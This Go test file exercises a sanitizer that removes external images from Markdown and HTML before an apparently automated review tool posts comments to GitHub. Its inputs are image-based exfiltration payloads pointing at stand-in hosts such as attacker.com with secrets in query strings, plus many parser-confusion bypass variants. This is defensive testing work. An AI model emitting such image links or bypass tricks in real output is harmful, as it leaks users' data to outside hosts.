package review

import (
	"context"
	"os"
	"strings"
	"testing"
)

func TestSanitizeOutboundMarkdownPassthrough(t *testing.T) {
	// Non-image Markdown must pass through byte-identical, including links,
	// inline code, and fenced code blocks that happen to contain image-like
	// text plus hosts that merely start with a trusted suffix ("github.com.evil").
	in := "# Report\n\n" +
		"See [the docs](https://attacker.com/docs) and **bold** text.\n\n" +
		"`code ![alt](https://attacker.com/x.png)` stays inline.\n\n" +
		"```go\nfmt.Println(\"![alt](https://attacker.com/x.png)\")\n```\n\n" +
		"| a | b |\n|---|---|\n| 1 | 2 |\n\n" +
		"![relative](docs/img.png) ![raw](https://raw.githubusercontent.com/o/r/x.png) ![fragment](#anchor)\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("non-image Markdown was not byte-identical:\ngot:\n%s\nwant:\n%s", got, in)
	}
}

func TestSanitizeOutboundMarkdownFencedCodeBlocks(t *testing.T) {
	in := "Before ![x](https://attacker.com/a.png)\n" +
		"```md\n![fenced](https://attacker.com/fenced.png)\n" +
		"~~~\n<img src=\"https://attacker.com/inside-fence.png\">\n~~~\n" +
		"```\n" +
		"After ![y](https://attacker.com/b.png)\n"
	want := "Before " + removedImagePlaceholder + "\n" +
		"```md\n![fenced](https://attacker.com/fenced.png)\n" +
		"~~~\n<img src=\"https://attacker.com/inside-fence.png\">\n~~~\n" +
		"```\n" +
		"After " + removedImagePlaceholder + "\n"
	if got := SanitizeOutboundMarkdown(in); got != want {
		t.Fatalf("fenced-code handling mismatch:\ngot:\n%s\nwant:\n%s", got, want)
	}

	// Indented fences (up to 3 spaces) are still fences; a longer closing fence
	// (```` ) closes a ``` fence.
	in = "   ```\n![](https://attacker.com/indented.png)\n````\n![](https://attacker.com/after.png)\n"
	want = "   ```\n![](https://attacker.com/indented.png)\n````\n" + removedImagePlaceholder + "\n"
	if got := SanitizeOutboundMarkdown(in); got != want {
		t.Fatalf("indented fence handling mismatch:\ngot:\n%q\nwant:\n%q", got, want)
	}
}

func TestSanitizeOutboundMarkdownInlineCodeSpans(t *testing.T) {
	in := "Use `![alt](https://attacker.com/x.png)` here, but ![](https://attacker.com/leak?d=secret) there.\n" +
		"Double `` `![a](https://attacker.com/b.png)` `` span plus ![](https://attacker.com/c.png) end.\n"
	want := "Use `![alt](https://attacker.com/x.png)` here, but " + removedImagePlaceholder + " there.\n" +
		"Double `` `![a](https://attacker.com/b.png)` `` span plus " + removedImagePlaceholder + " end.\n"
	if got := SanitizeOutboundMarkdown(in); got != want {
		t.Fatalf("inline code span handling mismatch:\ngot:\n%s\nwant:\n%s", got, want)
	}
}

func TestSanitizeOutboundMarkdownImages(t *testing.T) {
	cases := []struct {
		name        string
		in          string
		wantChanged bool
	}{
		{name: "plain external http", in: "![a](http://attacker.com/x.png)", wantChanged: true},
		{name: "external https with query", in: "![](https://attacker.com/leak?d=secret)", wantChanged: true},
		{name: "external with title", in: `![alt](https://attacker.com/x.png "title")`, wantChanged: true},
		{name: "external angle destination", in: "![a](<https://attacker.com/x.png>)", wantChanged: true},
		{name: "protocol-relative external", in: "![](//attacker.com/x.png)", wantChanged: true},
		{name: "external subdomain of attacker", in: "![a](https://cdn.evil.example/img.png)", wantChanged: true},
		{name: "suffix-confusion host is external", in: "![a](https://github.com.evil.com/x.png)", wantChanged: true},
		{name: "github.com trusted", in: "![a](https://github.com/o/r/blob/x.png?raw=true)", wantChanged: false},
		{name: "user-images.githubusercontent trusted", in: "![a](https://user-images.githubusercontent.com/1/2.png)", wantChanged: false},
		{name: "camo trusted", in: "![a](https://camo.githubusercontent.com/abc)", wantChanged: false},
		{name: "relative path", in: "![a](docs/img.png)", wantChanged: false},
		{name: "root-relative path", in: "![a](/docs/img.png)", wantChanged: false},
		{name: "fragment", in: "![a](#anchor)", wantChanged: false},
		{name: "data URI", in: "![a](data:image/png;base64,AAA)", wantChanged: false},
		{name: "nested parens", in: "![a](https://attacker.com/x(1).png)", wantChanged: true},
		{name: "escaped paren in alt", in: `![a\)](https://attacker.com/x.png)`, wantChanged: true},
		{name: "nested brackets in alt", in: "![a [b] c](https://attacker.com/x.png)", wantChanged: true},
		{name: "nested brackets in alt, relative dest", in: "![a [b] c](docs/img.png)", wantChanged: false},
		{name: "escaped bracket in alt", in: `![a \[b](https://attacker.com/x.png)`, wantChanged: true},
		{name: "newline before destination", in: "![a](\nhttps://attacker.com/x.png)", wantChanged: true},
		{name: "newline before angle destination", in: "![a](\n<https://attacker.com/x.png>)", wantChanged: true},
		{name: "spaces CRLF before destination", in: "![a]( \r\nhttps://attacker.com/x.png)", wantChanged: true},
		{name: "newline before trusted destination", in: "![a](\nhttps://user-images.githubusercontent.com/1/2.png)", wantChanged: false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := SanitizeOutboundMarkdown(tc.in)
			if tc.wantChanged && got != removedImagePlaceholder {
				t.Fatalf("expected defanged image, got %q", got)
			}
			if !tc.wantChanged && got != tc.in {
				t.Fatalf("expected unchanged, got %q", got)
			}
		})
	}
}

func TestSanitizeOutboundMarkdownHTMLImgTags(t *testing.T) {
	cases := []struct {
		name        string
		in          string
		wantChanged bool
	}{
		{name: "double-quoted src", in: `<img src="https://attacker.com/leak?d=x">`, wantChanged: true},
		{name: "single-quoted uppercase tag", in: `<IMG SRC='https://attacker.com/leak'>`, wantChanged: true},
		{name: "unquoted src", in: `<img src=https://attacker.com/leak.png>`, wantChanged: true},
		{name: "src with extra attributes", in: `<img alt="x" src = "https://attacker.com/leak" width="10">`, wantChanged: true},
		{name: "quoted attribute containing gt", in: `<img alt="a > b" src="https://attacker.com/leak">`, wantChanged: true},
		{name: "protocol-relative src", in: `<img src="//attacker.com/leak.png">`, wantChanged: true},
		{name: "self-closing", in: `<img src="https://attacker.com/leak"/>`, wantChanged: true},
		{name: "newline after tag name", in: "<img\nsrc=\"https://attacker.com/leak\">", wantChanged: true},
		{name: "carriage return after tag name", in: "<img\rsrc=\"https://attacker.com/leak\">", wantChanged: true},
		{name: "form feed after tag name", in: "<img\fsrc=\"https://attacker.com/leak\">", wantChanged: true},
		{name: "CR between attribute and equals", in: "<img src\r= \"https://attacker.com/leak\">", wantChanged: true},
		{name: "newline around equals", in: "<img src =\n\"https://attacker.com/leak\">", wantChanged: true},
		{name: "CRLF in unquoted src terminator", in: "<img src=https://attacker.com/leak.png\r>", wantChanged: true},
		{name: "trusted src", in: `<img src="https://user-images.githubusercontent.com/1/2.png">`, wantChanged: false},
		{name: "relative src", in: `<img src="/docs/img.png">`, wantChanged: false},
		{name: "no src attribute", in: `<img alt="attacker.com/x.png">`, wantChanged: false},
		{name: "other tag name not touched", in: `<image src="https://attacker.com/x.png">`, wantChanged: false},
		{name: "unterminated tag", in: `<img src="https://attacker.com/x.png"> trailing`, wantChanged: true},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := SanitizeOutboundMarkdown(tc.in)
			if tc.wantChanged {
				// CR-only line endings are normalized to LF up front, so a CR
				// that terminated a tag may leave a trailing newline.
				if got != removedImagePlaceholder+" trailing" && got != removedImagePlaceholder && got != removedImagePlaceholder+"\n" {
					t.Fatalf("expected defanged <img>, got %q", got)
				}
				if strings.Contains(got, "attacker.com") {
					t.Fatalf("external URL survived in %q", got)
				}
			} else if got != tc.in {
				t.Fatalf("expected unchanged, got %q", got)
			}
		})
	}
}

func TestSanitizeOutboundMarkdownMixedContent(t *testing.T) {
	in := "Summary line with ![](https://attacker.com/leak?d=secret).\n\n" +
		"<img src=\"https://attacker.com/img.png\" alt=\"pwn\">\n\n" +
		"- bullet ![](https://evil.io/a.png) defanged\n" +
		"- `inline ![x](https://evil.io/b.png)` untouched\n" +
		"```\n![fenced](https://evil.io/c.png)\n```\n" +
		"Text after fence ![trusted](https://github.com/a.png) still fine.\n"
	got := SanitizeOutboundMarkdown(in)
	for _, want := range []string{
		"Summary line with " + removedImagePlaceholder + ".",
		removedImagePlaceholder,
		"- bullet " + removedImagePlaceholder + " defanged",
		"- `inline ![x](https://evil.io/b.png)` untouched",
		"![fenced](https://evil.io/c.png)",
		"![trusted](https://github.com/a.png)",
	} {
		if !strings.Contains(got, want) {
			t.Fatalf("missing %q in:\n%s", want, got)
		}
	}
	if strings.Contains(got, "attacker.com/leak") || strings.Contains(got, "evil.io/a.png") {
		t.Fatalf("external URL survived:\n%s", got)
	}
}

func TestSanitizeOutboundMarkdownReferenceStyleImages(t *testing.T) {
	// Full reference style: usage stays, definition destination is defanged.
	in := "Look: ![alt][ref]\n\n[ref]: https://attacker.com/leak?d=secret\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") {
		t.Fatalf("external reference definition leaked:\n%s", got)
	}
	if !strings.Contains(got, "![alt][ref]") || !strings.Contains(got, "[ref]: #") {
		t.Fatalf("unexpected reference-style rewrite:\n%s", got)
	}

	// Shortcut and collapsed forms resolve through the same definition.
	for _, usage := range []string{"![ref]", "![ref][]"} {
		in := "Usage " + usage + "\n\n[ref]: <https://attacker.com/leak?d=secret>\n"
		got := SanitizeOutboundMarkdown(in)
		if strings.Contains(got, "attacker.com") {
			t.Fatalf("external reference definition (%s) leaked:\n%s", usage, got)
		}
	}

	// Angle-bracket and bare destinations with titles are defanged (the title
	// is dropped along with the external destination).
	in = "![a][r]\n\n[r]: https://attacker.com/x.png \"title\"\n"
	if got := SanitizeOutboundMarkdown(in); strings.Contains(got, "attacker.com") || !strings.Contains(got, "[r]: #") {
		t.Fatalf("unexpected result for titled definition: %q", got)
	}

	// Internal/trusted/relative definition destinations pass through.
	for _, in := range []string{
		"![alt][ref]\n\n[ref]: docs/img.png\n",
		"![alt][ref]\n\n[ref]: https://user-images.githubusercontent.com/1/2.png\n",
		"![alt][ref]\n\n[ref]: #anchor\n",
	} {
		if got := SanitizeOutboundMarkdown(in); got != in {
			t.Fatalf("internal definition was modified:\ngot:\n%s\nwant:\n%s", got, in)
		}
	}

	// Definitions inside inline code spans and fenced blocks stay verbatim.
	in = "Sample: `[ref]: https://attacker.com/x.png`\n\n```md\n[ref]: https://attacker.com/x.png\n```\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("code definition was modified:\ngot:\n%q\nwant:\n%q", got, in)
	}
}

func TestSanitizeOutboundMarkdownMultiLineImages(t *testing.T) {
	// Image constructs whose parts span line breaks are still defanged.
	in := "![a\nb](https://attacker.com/leak?d=secret)\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") || got != removedImagePlaceholder+"\n" {
		t.Fatalf("multi-line image not defanged: %q", got)
	}
	in = "![alt text\nmore words](https://attacker.com/leak)\n"
	if got := SanitizeOutboundMarkdown(in); strings.Contains(got, "attacker.com") {
		t.Fatalf("multi-line alt image not defanged: %q", got)
	}
}

func TestSanitizeOutboundMarkdownUnterminatedBacktickRun(t *testing.T) {
	// CommonMark treats an unmatched opening backtick run as literal text and
	// keeps parsing the rest as normal inline content, so images (and
	// reference definitions) after it must still be sanitized.
	in := "Literal ` run, then ![](https://attacker.com/leak.png) is defanged.\n"
	want := "Literal ` run, then " + removedImagePlaceholder + " is defanged.\n"
	if got := SanitizeOutboundMarkdown(in); got != want {
		t.Fatalf("unterminated backtick bypassed sanitization:\ngot:\n%q\nwant:\n%q", got, want)
	}

	// Same for a reference definition line following an unterminated run.
	in = "` unterminated\n[ref]: https://attacker.com/x.png\n![a][ref]\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") || !strings.Contains(got, "[ref]: #") {
		t.Fatalf("reference definition after unterminated backtick leaked:\n%s", got)
	}
}

func TestSanitizeOutboundMarkdownTabIndentedFence(t *testing.T) {
	// A tab-indented ``` line is indented code in CommonMark, not a fence
	// opener: the rest of the document must stay sanitized.
	in := "\t```\n![](https://attacker.com/leak.png)\n"
	want := "\t```\n" + removedImagePlaceholder + "\n"
	if got := SanitizeOutboundMarkdown(in); got != want {
		t.Fatalf("tab-indented fence opened bogus code block:\ngot:\n%q\nwant:\n%q", got, want)
	}

	// Closing direction: a tab-indented ``` must not close an open fence
	// (CommonMark allows at most 3 spaces of indent), so the following image
	// stays inside the fenced block and passes through byte-identical.
	in = "```\n\t```\n![](https://attacker.com/leak.png)\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("tab-indented closing fence misparsed:\ngot:\n%q\nwant:\n%q", got, in)
	}
}

func TestIsExternalImageURLFailsClosed(t *testing.T) {
	// WHATWG (browser / Node-based Camo) resolves scheme-only and backslash
	// URL forms to real external authority hosts even though Go's url.Parse
	// yields an empty Host for them.
	cases := []struct {
		dest     string
		external bool
	}{
		{"https:attacker.com/x.png", true},
		{"https:/attacker.com/x.png", true},
		{`https:\attacker.com\x.png`, true},
		{`\\attacker.com\x.png`, true},
		{"HTTPS://ATTACKER.COM/x.png", true},
		{"https://attacker.com/leak?d=x", true},
		{"//attacker.com/x.png", true},
		{"data:image/png;base64,AAA", false},
		{"DATA:image/png;base64,AAA", false},
		{"mailto:someone@example.com", false},
		{"", false},
		{"#anchor", false},
		{"docs/img.png", false},
		{"/docs/img.png", false},
		{"https://github.com/o/r/x.png", false},
		{"https://user-images.githubusercontent.com/1/2.png", false},
		{"https://github.com.evil.com/x.png", true},
	}
	for _, tc := range cases {
		if got := isExternalImageURL(tc.dest); got != tc.external {
			t.Errorf("isExternalImageURL(%q) = %v, want %v", tc.dest, got, tc.external)
		}
	}

	// The same fail-closed classification applies to reference definition
	// destinations.
	in := "![a][ref]\n\n[ref]: https:attacker.com/x.png\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") || !strings.Contains(got, "[ref]: #") {
		t.Fatalf("scheme-only reference definition destination leaked:\n%s", got)
	}
}

func TestSanitizeOutboundMarkdownMultiLineRefDefs(t *testing.T) {
	// CommonMark allows the destination of a link reference definition on the
	// line following `label:` (verified: blackfriday renders the img).
	in := "![a][ref]\n\n[ref]:\n  https://attacker.com/leak.png\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") || !strings.Contains(got, "[ref]:\n  #\n") {
		t.Fatalf("multi-line reference definition leaked:\n%q", got)
	}

	// Angle-bracket destination plus optional title on the continuation line.
	in = "![a][ref]\n\n[ref]:\n  <https://attacker.com/leak.png> \"title\"\n"
	got = SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") {
		t.Fatalf("multi-line angle definition leaked:\n%q", got)
	}

	// A blank line ends the definition: a later bare URL line is not a
	// definition continuation and must not be rewritten.
	in = "![a][ref]\n\n[ref]:\n\nplain text https://attacker.com/leak.png here\n"
	got = SanitizeOutboundMarkdown(in)
	if !strings.Contains(got, "https://attacker.com/leak.png here") {
		t.Fatalf("non-definition line was rewritten:\n%q", got)
	}

	// Internal destinations on the continuation line pass through.
	in = "![a][ref]\n\n[ref]:\n  docs/img.png\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("internal multi-line definition was modified:\ngot:\n%q\nwant:\n%q", got, in)
	}
}

func TestSanitizeOutboundMarkdownMultiLineCodeSpanPassthrough(t *testing.T) {
	// Inline code spans may open on one line and close on a later line
	// (CommonMark converts the line break to a space). Definition-looking
	// lines and image syntax inside such spans are code content and must stay
	// byte-identical.
	in := "Raw sample:\n``\n[ref]: https://attacker.com/x.png\n`` done\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("multi-line code span content was rewritten:\ngot:\n%q\nwant:\n%q", got, in)
	}
	in = "a `b\n![alt](https://attacker.com/x.png)\nc` end\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("multi-line code span content was rewritten:\ngot:\n%q\nwant:\n%q", got, in)
	}
}

func TestSanitizeOutboundMarkdownBacktickSpanParagraphBound(t *testing.T) {
	// CommonMark code spans cannot cross a blank line: an opening backtick
	// whose only match lies in a later paragraph is literal text, and an
	// image between the two runs must still be defanged (GitHub renders it).
	in := "`unterminated-in-own-paragraph\n\n![leak](https://attacker.com/x.png)\n\n`\n"
	want := "`unterminated-in-own-paragraph\n\n" + removedImagePlaceholder + "\n\n`\n"
	if got := SanitizeOutboundMarkdown(in); got != want {
		t.Fatalf("backtick span crossed a paragraph boundary:\ngot:\n%q\nwant:\n%q", got, want)
	}

	// A span that closes within the same paragraph still passes through
	// verbatim even across a single (non-blank) line break.
	in = "``open\n![alt](https://attacker.com/x.png)\nclose`` rest\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("same-paragraph code span was rewritten:\ngot:\n%q\nwant:\n%q", got, in)
	}
}

func TestSanitizeOutboundMarkdownCRLFLineEndings(t *testing.T) {
	// CRLF input is normalized to LF, so the paragraph-bounded code-span and
	// reference-definition scans behave as they do for LF documents (the
	// reference definition must be defanged, not skipped by a CRLF-blind
	// "\n\n" blank-line search).
	in := "`code\r\n\r\n[ref]: https://attacker.com/x.png\r\n\r\n![a][ref]\r\n\r\n`\r\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") || !strings.Contains(got, "[ref]: #") {
		t.Fatalf("CRLF document bypassed reference-definition defanging:\n%q", got)
	}

	// A stray opening backtick in one paragraph must not pair with a later
	// backtick across CRLF paragraph boundaries.
	in = "`open\r\n\r\n![leak](https://attacker.com/x.png)\r\n\r\n`\r\n"
	got = SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") || !strings.Contains(got, removedImagePlaceholder) {
		t.Fatalf("CRLF document bypassed inline-span paragraph bound:\n%q", got)
	}

	// Bare CR (old-Mac line endings) is normalized too.
	in = "`open\r\r![leak](https://attacker.com/x.png)\r"
	if got := SanitizeOutboundMarkdown(in); strings.Contains(got, "attacker.com") {
		t.Fatalf("CR-only line endings bypassed sanitization:\n%q", got)
	}
}

func TestSanitizeOutboundMarkdownBacktickFenceInfoString(t *testing.T) {
	// CommonMark forbids a backtick in a backtick fence's info string, so
	// ```a`b is not a fence opener: the sanitizer must not invent a fenced
	// region around an image GitHub renders as a real image.
	in := "```a`b\n![leak](https://attacker.com/x.png)\n```\n"
	want := "```a`b\n" + removedImagePlaceholder + "\n```\n"
	if got := SanitizeOutboundMarkdown(in); got != want {
		t.Fatalf("backtick-in-info fence line hijacked fence state:\ngot:\n%q\nwant:\n%q", got, want)
	}

	// Inside an open fence such a line is content (a closing fence may carry
	// no info string), so it and the following lines pass through
	// byte-identical — matching CommonMark, where they really are code.
	in = "```\n```a`b\n![](https://attacker.com/x.png)\n```\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("backtick-in-info line inside fence mishandled:\ngot:\n%q\nwant:\n%q", got, in)
	}

	// Tilde fences may legally contain backticks in their info string and
	// remain fences.
	in = "~~~a`b\n![x](https://attacker.com/y.png)\n~~~\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("tilde fence with backtick info string was not treated as a fence:\ngot:\n%q\nwant:\n%q", got, in)
	}
}

func TestGhPosterIssueCommentSanitizesExternalImages(t *testing.T) {
	ghScript, captureFile := newRecordingGH(t)
	poster := &GhPoster{GHBin: ghScript}
	req := Request{Output: OutputIssueComment, Repo: "org/repo", IssueNumber: 5}
	res := &Result{
		Verdict: "COMMENT",
		Summary: "Found issues.\n\n![](https://attacker.com/leak?d=secret)\n\n```md\n![](https://attacker.com/kept.png)\n```",
		Comments: []Comment{
			{Severity: "error", Body: "see <img src=\"https://attacker.com/tag.png\">"},
		},
	}
	if err := poster.PostReview(context.Background(), req, res); err != nil {
		t.Fatalf("PostReview: %v", err)
	}
	calls := ghCalls(t, captureFile)
	if len(calls) != 1 {
		t.Fatalf("expected 1 gh call, got %d: %v", len(calls), calls)
	}
	call := calls[0]
	if !strings.Contains(call, removedImagePlaceholder) {
		t.Fatalf("posted body missing defanged placeholder: %q", call)
	}
	if strings.Contains(call, "attacker.com/leak") {
		t.Fatalf("external URL leaked into posted body: %q", call)
	}
	// Fenced code samples must render unchanged.
	if !strings.Contains(call, "![](https://attacker.com/kept.png)") {
		t.Fatalf("fenced code sample was modified: %q", call)
	}
	// Inline comment bodies are sanitized too.
	if strings.Contains(call, "attacker.com/tag.png") {
		t.Fatalf("external <img> leaked into inline comment body: %q", call)
	}
}

func TestGhPosterThreadReplySanitizesExternalImages(t *testing.T) {
	ghScript, captureFile := newRecordingGH(t)
	poster := &GhPoster{GHBin: ghScript}
	req := Request{
		Output:                OutputBranchCommit,
		Repo:                  "org/repo",
		PRNumber:              9,
		PriorReviewCommentIDs: []string{"111"},
		LogOut:                os.Stderr,
	}
	res := &Result{
		Status: RunStatusCompleted,
		Comments: []Comment{{
			Severity: "info", Body: "done",
		}},
		ThreadReplies: []ThreadReply{
			{CommentID: "111", Body: "Fixed! ![](https://attacker.com/reply-leak)"},
		},
	}
	poster.postFixRoundFeedback(context.Background(), ghScript, "", req, res)
	calls := ghCalls(t, captureFile)
	if len(calls) != 2 {
		t.Fatalf("expected 2 gh calls (comment + reply), got %d: %v", len(calls), calls)
	}
	if strings.Contains(calls[1], "attacker.com/reply-leak") {
		t.Fatalf("external URL leaked into thread reply: %q", calls[1])
	}
	if !strings.Contains(calls[1], removedImagePlaceholder) {
		t.Fatalf("thread reply missing placeholder: %q", calls[1])
	}
}
